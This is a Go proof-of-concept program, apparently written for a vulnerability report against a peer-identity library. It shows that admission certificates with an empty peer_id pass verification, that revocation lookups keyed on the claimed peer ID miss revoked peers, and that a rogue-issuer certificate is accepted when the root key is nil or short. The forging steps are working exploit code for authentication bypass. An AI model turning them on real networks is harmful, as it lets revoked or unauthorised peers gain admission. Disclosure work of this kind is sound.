// PoC1: AdmissionCert with empty peer_id verifies despite spec rule 5
// ("peer_id must equal the PeerID derived from subject_pubkey"), and a
// peer revoked BY PEER ID then escapes IsRevokedPeer lookups that key off
// claims.PeerID. Also demonstrates the nil-rootPub footgun: VerifyAdmissionCert
// silently skips issuer anchoring when rootPub is not exactly 32 bytes.
package main

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"time"

	"github.com/w3743/salp/pkg/identity"
)

func main() {
	fail := 0
	report := func(name string, ok bool, detail string) {
		status := "OK  "
		if !ok {
			status = "FAIL"
			fail++
		}
		fmt.Printf("[%s] %s: %s\n", status, name, detail)
	}

	rootPub, rootPriv, _ := ed25519.GenerateKey(rand.Reader)
	subPub, _, _ := ed25519.GenerateKey(rand.Reader)
	now := time.Now()

	// Hand-craft a canonical cert JSON with peer_id omitted entirely, exactly
	// the bytes an off-spec issuer would sign. canonicalAdmissionCert is
	// unexported, so build the same bytes by hand (field order + omitempty).
	// canonicalAdmissionCert has NO omitempty on peer_id, so the verifier's
	// canonical bytes always contain "peer_id":"" for an empty peer id. Sign
	// exactly those bytes (field order per types.go).
	type rawCert struct {
		V             int    `json:"v"`
		NetworkID     string `json:"network_id"`
		PeerID        string `json:"peer_id"`
		SubjectPubKey string `json:"subject_pubkey"`
		KEMPubKey     string `json:"kem_pubkey,omitempty"`
		IssuedAt      int64  `json:"issued_at"`
		ExpiresAt     int64  `json:"expires_at"`
		IssuerPubKey  string `json:"issuer_pubkey"`
		Signature     string `json:"signature,omitempty"`
	}
	body := rawCert{
		V:             1,
		NetworkID:     "salp-global",
		PeerID:        "", // signed as the empty string, per canonical layout
		SubjectPubKey: base64.RawURLEncoding.EncodeToString(subPub),
		IssuedAt:      now.Add(-time.Minute).Unix(),
		ExpiresAt:     now.Add(time.Hour).Unix(),
		IssuerPubKey:  base64.RawURLEncoding.EncodeToString(rootPub),
	}
	bodyBytes, _ := json.Marshal(body)
	body.Signature = base64.RawURLEncoding.EncodeToString(ed25519.Sign(rootPriv, bodyBytes))
	certBytes, _ := json.Marshal(body)

	// 1. VerifyAdmissionCert ACCEPTS the empty peer_id cert.
	claims, err := identity.VerifyAdmissionCert(certBytes, rootPub, now)
	report("empty peer_id accepted", err == nil, fmt.Sprintf("err=%v", err))
	report("claims.PeerID empty", err == nil && claims.PeerID == "", fmt.Sprintf("claims.PeerID=%q", safePeerID(claims)))

	// 2. Owner revokes the peer BY PEER ID (documented: RevokePeer takes a peer
	// key base64 or a peer ID). The canonical TLS admission path derives the
	// peer ID itself (admission_tls.go checkAdmission), so it still catches it:
	trust := identity.NewTrustStore(rootPub)
	peerID := identity.PeerIDFromPublic(subPub)
	trust.RevokePeer(peerID)
	report("TLS path catches peer-ID revocation",
		trust.IsRevokedPeer(peerID, subPub), "checkAdmission derives peerID from pubkey")

	// 3. But consumers that key off claims.PeerID (updater/community.go:
	// IsRevokedPeer(verified.PeerID, verified.SubjectPubKey); pluginhost
	// verifyCertAgainstAnyRoot path) MISS the revocation because claims.PeerID
	// is "" and the stored revocation entry is the hex peer ID, not base64.
	report("claims.PeerID-keyed lookup misses revocation",
		!trust.IsRevokedPeer(claims.PeerID, subPub),
		fmt.Sprintf("IsRevokedPeer(%q, pub) = false despite RevokePeer(%q)", claims.PeerID, peerID))

	// 4. Same cert verified against a WRONG root when rootPub is nil: issuer
	// anchoring is skipped entirely (verify.go: `len(rootPub)==32 &&` guard).
	roguePub, roguePriv, _ := ed25519.GenerateKey(rand.Reader)
	rogue := rawCert{
		V:             1,
		NetworkID:     "salp-global",
		PeerID:        "",
		SubjectPubKey: base64.RawURLEncoding.EncodeToString(subPub),
		IssuedAt:      now.Add(-time.Minute).Unix(),
		ExpiresAt:     now.Add(time.Hour).Unix(),
		IssuerPubKey:  base64.RawURLEncoding.EncodeToString(roguePub), // not the real root
	}
	rbody, _ := json.Marshal(rogue)
	rogue.Signature = base64.RawURLEncoding.EncodeToString(ed25519.Sign(roguePriv, rbody))
	rbytes, _ := json.Marshal(rogue)
	_, err32 := identity.VerifyAdmissionCert(rbytes, rootPub, now)
	_, errNil := identity.VerifyAdmissionCert(rbytes, nil, now)
	_, errShort := identity.VerifyAdmissionCert(rbytes, rootPub[:20], now)
	report("wrong-root cert rejected with 32-byte root", err32 != nil, fmt.Sprintf("err=%v", err32))
	report("wrong-root cert ACCEPTED with nil root (footgun)", errNil == nil, fmt.Sprintf("err=%v", errNil))
	report("wrong-root cert ACCEPTED with 20-byte root (footgun)", errShort == nil, fmt.Sprintf("err=%v", errShort))

	if fail > 0 {
		os.Exit(1)
	}
}

func safePeerID(c *identity.AdmissionClaims) string {
	if c == nil {
		return "<nil>"
	}
	return c.PeerID
}
